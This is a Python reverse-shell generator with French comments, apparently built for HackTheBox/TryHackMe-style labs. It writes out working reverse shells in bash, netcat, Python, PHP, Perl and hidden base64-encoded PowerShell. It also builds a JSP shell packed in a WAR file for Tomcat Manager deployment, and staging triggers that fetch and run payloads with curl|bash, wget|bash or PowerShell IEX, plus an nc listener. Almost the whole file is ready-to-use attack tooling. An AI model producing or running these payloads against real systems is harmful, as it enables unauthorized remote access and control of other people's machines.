"""Générateur de reverse shells et petites aides réseau."""

from __future__ import annotations

import base64
import io
import ipaddress
import re
import socket
import subprocess
import zipfile


def detect_lhost() -> str:
    """IP de tun0 (VPN HTB/THM) en priorité, sinon la première IP non locale."""
    try:
        out = subprocess.run(["ip", "-o", "-4", "addr", "show"], capture_output=True,
                             text=True, timeout=2, encoding="utf-8", errors="replace").stdout
    except (OSError, subprocess.TimeoutExpired):
        out = ""
    addrs = re.findall(r"^\d+:\s+(\S+)\s+inet\s+([\d.]+)", out, re.M)
    for iface, ip in addrs:
        if iface.startswith("tun"):
            return ip
    for iface, ip in addrs:
        if not ipaddress.ip_address(ip).is_loopback:
            return ip
    # Repli sans la commande `ip` : IP source de la route par défaut (aucun paquet envoyé)
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect(("10.255.255.255", 1))
            return s.getsockname()[0]
    except OSError:
        return ""


def _check(lhost: str, lport: int) -> int:
    ipaddress.ip_address(lhost)           # refuse tout ce qui n'est pas une IP
    lport = int(lport)
    if not 0 < lport < 65536:
        raise ValueError("Port invalide")
    return lport


def bash_payload(lhost: str, lport: int) -> str:
    return f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"


def powershell_payload(lhost: str, lport: int) -> str:
    return (
        f"$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();"
        "[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
        "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);"
        "$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);"
        "$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
    )


def jsp_shell_payload(lhost: str, lport: int) -> str:
    """JSP minimal, relaie un shell /bin/sh vers lhost:lport (Tomcat Manager : WAR, Jerry)."""
    lport = _check(lhost, lport)
    return (
        '<%@ page import="java.lang.*,java.util.*,java.io.*,java.net.*" %>\n'
        "<%\n"
        f'String host="{lhost}";int port={lport};String cmd="/bin/sh";\n'
        "Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();\n"
        "Socket s=new Socket(host,port);\n"
        "InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();\n"
        "OutputStream po=p.getOutputStream(),so=s.getOutputStream();\n"
        "while(!s.isClosed()){\n"
        "while(pi.available()>0)so.write(pi.read());\n"
        "while(pe.available()>0)so.write(pe.read());\n"
        "while(si.available()>0)po.write(si.read());\n"
        "so.flush();po.flush();Thread.sleep(50);\n"
        "try{p.exitValue();break;}catch(Exception e){}\n"
        "}\n"
        "p.destroy();s.close();\n"
        "%>\n"
    )


def build_war(lhost: str, lport: int, jsp_name: str = "shell") -> tuple[str, bytes]:
    """(nom du .jsp, contenu du .war) : un seul JSP à la racine, c'est un .war valide pour le
    Tomcat Manager (/manager/text/deploy) — pas besoin de web.xml, le mapping *.jsp est déjà
    dans le web.xml par défaut de Tomcat. Ouvre le shell en visitant /<app>/<jsp_name>.jsp."""
    jsp_name = re.sub(r"[^A-Za-z0-9_-]", "", jsp_name) or "shell"
    payload = jsp_shell_payload(lhost, lport)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(f"{jsp_name}.jsp", payload)
    return jsp_name, buf.getvalue()


def build_shells(lhost: str, lport: int) -> list[dict]:
    lport = _check(lhost, lport)

    bash = bash_payload(lhost, lport)
    ps = powershell_payload(lhost, lport)
    ps_b64 = base64.b64encode(ps.encode("utf-16le")).decode()
    bash_b64 = base64.b64encode(bash.encode()).decode()

    return [
        {"name": "Bash", "os": "linux", "cmd": bash},
        {"name": "Bash (base64, évite les caractères spéciaux)", "os": "linux",
         "cmd": f"echo {bash_b64} | base64 -d | bash"},
        {"name": "Netcat mkfifo", "os": "linux",
         "cmd": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {lhost} {lport} >/tmp/f"},
        {"name": "Python3", "os": "linux",
         "cmd": f"python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{lhost}\",{lport}));"
                "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/bash\")'"},
        {"name": "PHP", "os": "linux",
         "cmd": f"php -r '$s=fsockopen(\"{lhost}\",{lport});exec(\"sh <&3 >&3 2>&3\");'"},
        {"name": "Perl", "os": "linux",
         "cmd": f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
                "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");"
                "open(STDERR,\">&S\");exec(\"sh -i\");};'"},
        {"name": "PowerShell (base64)", "os": "windows", "cmd": f"powershell -nop -w hidden -e {ps_b64}"},
        {"name": "Upgrade TTY", "os": "linux",
         "cmd": "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'  # puis Ctrl+Z, "
                "stty raw -echo; fg, export TERM=xterm"},
    ]


def staging(lhost: str, lport: int, os_name: str = "linux", http_port: int = 8000) -> dict:
    """Chaîne « serve payload → trigger → catch » prête à monter en une fois.

    Renvoie `{os, filename, content, url, trigger, listener}` :
    - `content` : le script à déposer dans le dossier servi (`rev.sh` ou `rev.ps1`) ;
    - `url` : l'URL de staging (http://LHOST:PORT/<fichier>) ;
    - `trigger` : le one-liner à exécuter **sur la cible** pour télécharger et lancer
      le payload (plusieurs variantes selon les outils présents) ;
    - `listener` : la commande du catcher (netcat), pour mémoire.
    """
    lport = _check(lhost, lport)
    http_port = int(http_port)
    if not 0 < http_port < 65536:
        raise ValueError("Port HTTP invalide")
    if http_port == lport:
        raise ValueError("Le port HTTP et le port du listener doivent être différents")
    base = f"http://{lhost}:{http_port}"
    if str(os_name).lower().startswith("win"):
        filename = "rev.ps1"
        content = powershell_payload(lhost, lport) + "\n"
        url = f"{base}/{filename}"
        trigger = [
            {"name": "PowerShell (IEX en mémoire)",
             "cmd": f"powershell -nop -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('{url}')\""},
            {"name": "PowerShell (téléchargé puis lancé)",
             "cmd": f"powershell -nop -w hidden -c \"(New-Object Net.WebClient).DownloadFile('{url}',"
                    f"\\\"$env:TEMP\\rev.ps1\\\");. $env:TEMP\\rev.ps1\""},
        ]
        listener = f"nc -lvnp {lport}"
    else:
        filename = "rev.sh"
        content = "#!/bin/sh\n" + bash_payload(lhost, lport) + "\n"
        url = f"{base}/{filename}"
        trigger = [
            {"name": "curl", "cmd": f"curl -s {url} | bash"},
            {"name": "wget", "cmd": f"wget -qO- {url} | bash"},
        ]
        listener = f"nc -lvnp {lport}"
    return {"os": "windows" if str(os_name).lower().startswith("win") else "linux",
            "filename": filename, "content": content, "url": url,
            "trigger": trigger, "listener": listener}
